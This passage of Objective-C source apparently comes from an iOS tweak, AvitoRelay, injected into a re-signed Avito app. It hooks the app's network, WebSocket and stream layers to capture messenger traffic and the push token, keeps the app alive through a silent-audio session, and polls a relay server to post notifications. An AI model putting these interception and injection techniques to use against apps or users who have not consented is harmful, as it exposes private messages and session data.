        [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
        req.HTTPBody = payload;
        [[[NSURLSession sharedSession] dataTaskWithRequest:req completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
            @try {
                if (!d) return;
                id j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
                NSArray *items = [j isKindOfClass:NSDictionary.class] ? j[@"notifications"] : nil;
                if (![items isKindOfClass:NSArray.class] || items.count == 0) return;
                // The silent-audio keepalive holds a .playback session, routing the banner's sound to
                // MEDIA volume. Briefly yield the session so the sound plays on the RINGER, held alive
                // by a background task, then restore the keepalive.
                UIApplication *uapp = [UIApplication sharedApplication];
                UIBackgroundTaskIdentifier bgt = uapp ? [uapp beginBackgroundTaskWithExpirationHandler:^{}] : UIBackgroundTaskInvalid;
                @try { [[AVAudioSession sharedInstance] setActive:NO
                            withOptions:AVAudioSessionSetActiveOptionNotifyOthersOnDeactivation error:nil]; } @catch (__unused id e3) {}
                for (id it in items) if ([it isKindOfClass:NSDictionary.class]) PostLocal(it);
                dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.2 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
                    KeepAliveEnsure();
                    if (uapp && bgt != UIBackgroundTaskInvalid) [uapp endBackgroundTask:bgt];
                });
            } @catch (__unused id e2) {}
        }] resume];
    } @catch (__unused id e) {}
}

// Turn the whole thing on once (idempotent). Called when a register response confirms keepAlive.
static void StartKeepAliveAndPoll(void) {
    @try {
        if (!gKeepAlive || gPollTimer) return;
        KeepAliveStart();
        [[NSNotificationCenter defaultCenter] addObserverForName:AVAudioSessionInterruptionNotification
            object:nil queue:nil usingBlock:^(NSNotification *note) {
                NSNumber *type = note.userInfo[AVAudioSessionInterruptionTypeKey];
                if (type.unsignedIntegerValue == AVAudioSessionInterruptionTypeEnded)
                    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), gQueue, ^{ KeepAliveEnsure(); });
            }];
        gPollTimer = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER, 0, 0, gQueue);
        dispatch_source_set_timer(gPollTimer, dispatch_time(DISPATCH_TIME_NOW, 0),
                                  (uint64_t)(5 * NSEC_PER_SEC), (uint64_t)(1 * NSEC_PER_SEC));
        dispatch_source_set_event_handler(gPollTimer, ^{ PollPending(); });
        dispatch_resume(gPollTimer);
        NSLog(@"[AvitoRelay] keepalive+poll started");
    } @catch (__unused id e) {}
}

// ---- lifecycle --------------------------------------------------------------------------------
// The dylib is injected into the app's extensions too (zsign -P) for the shim's App-Group remap;
// the relay hooks are for the container app only. Bail out in an extension.
static BOOL RunningInAppExtension(void) {
    return [[[NSBundle mainBundle] bundlePath] hasSuffix:@".appex"]
        || [[NSBundle mainBundle] objectForInfoDictionaryKey:@"NSExtension"] != nil;
}

__attribute__((constructor))
static void AvitoRelayInit(void) {
    if (RunningInAppExtension()) return;
    gQueue = dispatch_queue_create("avitorelay", DISPATCH_QUEUE_SERIAL);
    gTraces = [NSMutableArray array];
    gTraceSeen = [NSMutableSet set];
    gWsFrames = [NSMutableArray array];
    NSLog(@"[AvitoRelay] ctor bundle=%@", RealBundleId());
    HookNotificationSettings();  // Avito's own status checks read the real-bundle center
    HookURLSessionResume();      // capture the messenger request shape for the mirror
    HookWebSocket();             // capture NSURLSessionWebSocketTask frames (if the app uses that)
    HookStreamsForWs();          // capture the SwiftWebSocket messenger realtime at the NSStream layer

    // Grant notification permission on the real-bundle-scoped center (the re-sign gap: Avito never
    // asks, so iOS drops our alerts). dispatch_once inside, so repeated activations prompt at most
    // once. Also try shortly after launch for a cold launch straight into the foreground.
    [[NSNotificationCenter defaultCenter] addObserverForName:@"UIApplicationDidBecomeActiveNotification"
                                                      object:nil queue:[NSOperationQueue mainQueue]
                                                  usingBlock:^(__unused NSNotification *n) { RequestNotificationAuthorization(); }];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{ RequestNotificationAuthorization(); });

    // Hook the APNs delegate once the app is active, then register; re-register on background/return
    // and when the delegate first issues a token. We capture the token; Avito keeps its own handling.
    __block BOOL hooked = NO;
    for (NSString *name in @[@"UIApplicationDidBecomeActiveNotification", @"UIApplicationDidEnterBackgroundNotification"]) {
        BOOL isActive = [name isEqualToString:@"UIApplicationDidBecomeActiveNotification"];
        [[NSNotificationCenter defaultCenter] addObserverForName:name object:nil queue:[NSOperationQueue mainQueue]
                                                      usingBlock:^(__unused NSNotification *n) {
            if (!hooked) { HookDelegateApns(); hooked = YES; }
            if (gKeepAlive) KeepAliveEnsure();   // recover the silent-audio keepalive on return
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC)), gQueue, ^{ Register(isActive); });
        }];
    }
}
